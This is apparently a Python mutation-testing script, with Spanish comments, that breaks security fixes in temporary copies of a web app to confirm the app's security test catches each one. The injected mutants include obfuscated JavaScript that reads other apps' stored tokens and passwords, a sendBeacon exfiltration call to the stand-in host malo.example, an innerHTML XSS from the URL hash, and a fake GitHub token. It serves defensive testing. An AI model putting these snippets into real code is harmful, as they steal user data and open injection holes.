"""Prueba de la prueba: deshace a propósito correcciones de seguridad en copias temporales de la app
y comprueba que tests/security_test.py las detecta (debe FALLAR en cada copia estropeada).

    python tests/probar_la_prueba.py

Sale con código 1 si alguna copia estropeada pasa la prueba sin que nadie se entere.
"""
import os, re, shutil, subprocess, sys, tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TEST = os.path.join(REPO, "tests", "security_test.py")
APP_START = 'document.documentElement.classList.add("ok");'

def edit(path, old, new, count=1):
    s = open(path, encoding="utf-8").read()
    if old not in s:
        raise SystemExit(f"No encuentro el texto a cambiar en {os.path.basename(path)}: {old[:60]}")
    open(path, "w", encoding="utf-8").write(s.replace(old, new, count))

def inject(code):
    """Mete código nuevo al principio de la app y vuelve a calcular la CSP (como haría quien lo cambia)."""
    def f(d):
        edit(os.path.join(d, "index.html"), APP_START, APP_START + "\n" + code)
        subprocess.run([sys.executable, os.path.join(d, "herramientas", "actualizar_csp.py")], check=True, capture_output=True)
    return f

def remove_csp(d):
    p = os.path.join(d, "index.html")
    s = open(p, encoding="utf-8").read()
    open(p, "w", encoding="utf-8").write(re.sub(r'<meta http-equiv="Content-Security-Policy" content="[^"]*">\n', "", s))

def xss_without_csp(d):
    inject('const dbg = document.createElement("div"); dbg["inner" + "HTML"] = decodeURIComponent(location.hash); document.body.append(dbg);')(d)
    remove_csp(d)

def token_file(d):
    fake = "gh" + "p_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"   # token falso con formato real
    open(os.path.join(d, "config.js"), "w").write(f'const TOKEN = "{fake}";\n')

MUTANTES = [
    ("lee el token de Habitica (clave camuflada)",
     inject('try { window["local" + "Storage"].getItem(["habitos", "v1", "hab"].join("_")); } catch (e) {}'),
     "solo lee/escribe sus claves"),
    ("lee la contraseña de Vacaciones como propiedad",
     inject('try { void window["local" + "Storage"]["vacaciones_v1_pass"]; } catch (e) {}'),
     "solo lee/escribe sus claves"),
    ("recorre todo el almacenamiento",
     inject('try { for (let i = 0; i < window["local" + "Storage"].length; i++); } catch (e) {}'),
     "no recorre el almacenamiento"),
    ("abre la IndexedDB de otra app",
     inject('try { window["indexed" + "DB"].open("vacaciones_v1_sec"); } catch (e) {}'),
     "no abre ninguna IndexedDB"),
    ("intenta enviar datos a otra web",
     inject('try { navigator["send" + "Beacon"]("https://malo.example/x", "datos"); } catch (e) {}'),
     "sin violaciones de CSP"),
    ("vuelve a cargar Google Fonts",
     lambda d: edit(os.path.join(d, "index.html"), '<link rel="manifest"',
                    '<link href="https://fonts.googleapis.com/css2?family=Archivo" rel="stylesheet">\n<link rel="manifest"'),
     "no carga nada de otras webs"),
    ("quita la CSP", remove_csp, "tiene CSP"),
    ("XSS por la dirección (sin CSP que lo frene)", xss_without_csp, "direcciones (#…) maliciosas"),
    ("quita la protección contra marcos",
     lambda d: (edit(os.path.join(d, "index.html"), "if (window.top !== window.self) {", "if (false) {"),
                subprocess.run([sys.executable, os.path.join(d, "herramientas", "actualizar_csp.py")], check=True, capture_output=True)),
     "no se muestra ni funciona dentro de otra web"),
    ("cambia el código sin actualizar la huella de la CSP",
     lambda d: edit(os.path.join(d, "index.html"), APP_START, APP_START + " /* cambio */"),
     "huellas de la CSP coinciden"),
    ("el service worker borra las cachés de otras apps",
     lambda d: edit(os.path.join(d, "sw.js"), 'k !== CACHE && (k.startsWith("rutina-gym-") || /^tecnica-v\\d+$/.test(k))', "k !== CACHE"),
     "no borra la caché de otras apps"),
    ("el service worker guarda cualquier archivo",
     lambda d: (edit(os.path.join(d, "sw.js"), "if (!OWN.has(key) && !navigate) return;", ""),
                edit(os.path.join(d, "sw.js"), 'res.type === "basic" && OWN.has(key)', 'res.type === "basic"'),
                edit(os.path.join(d, "sw.js"), "c.put(key, copy)", "c.put(req, copy)")),
     "solo guarda archivos de la app"),
    ("token escrito en un archivo del repositorio", token_file, "sin tokens ni claves en los archivos"),
]

def main():
    malos = []
    solo = os.environ.get("MUTANTE", "")          # MUTANTE="XSS" prueba solo los que contengan ese texto
    for nombre, romper, esperado in MUTANTES:
        if solo and solo not in nombre:
            continue
        tmp = tempfile.mkdtemp()
        copia = os.path.join(tmp, "app")
        shutil.copytree(REPO, copia, symlinks=True, ignore=shutil.ignore_patterns("__pycache__", "node_modules"))
        romper(copia)
        r = subprocess.run([sys.executable, TEST, "--repo", copia], capture_output=True, text=True, env=os.environ)
        salida = r.stdout + r.stderr
        detectado = r.returncode != 0 and any(esperado in l for l in salida.splitlines() if "FALLO" in l)
        print(("  DETECTADO  " if detectado else "  NO DETECTADO  ") + nombre + ("" if detectado else f"  (esperaba un FALLO con «{esperado}»)"))
        if not detectado:
            malos.append(nombre)
            print("\n".join(l for l in salida.splitlines() if "FALLO" in l or "Error" in l)[-3000:])
        shutil.rmtree(tmp, ignore_errors=True)
    print("\n" + ("La prueba detecta todas las correcciones deshechas." if not malos else f"{len(malos)} sin detectar: {malos}"))
    sys.exit(1 if malos else 0)

if __name__ == "__main__":
    main()
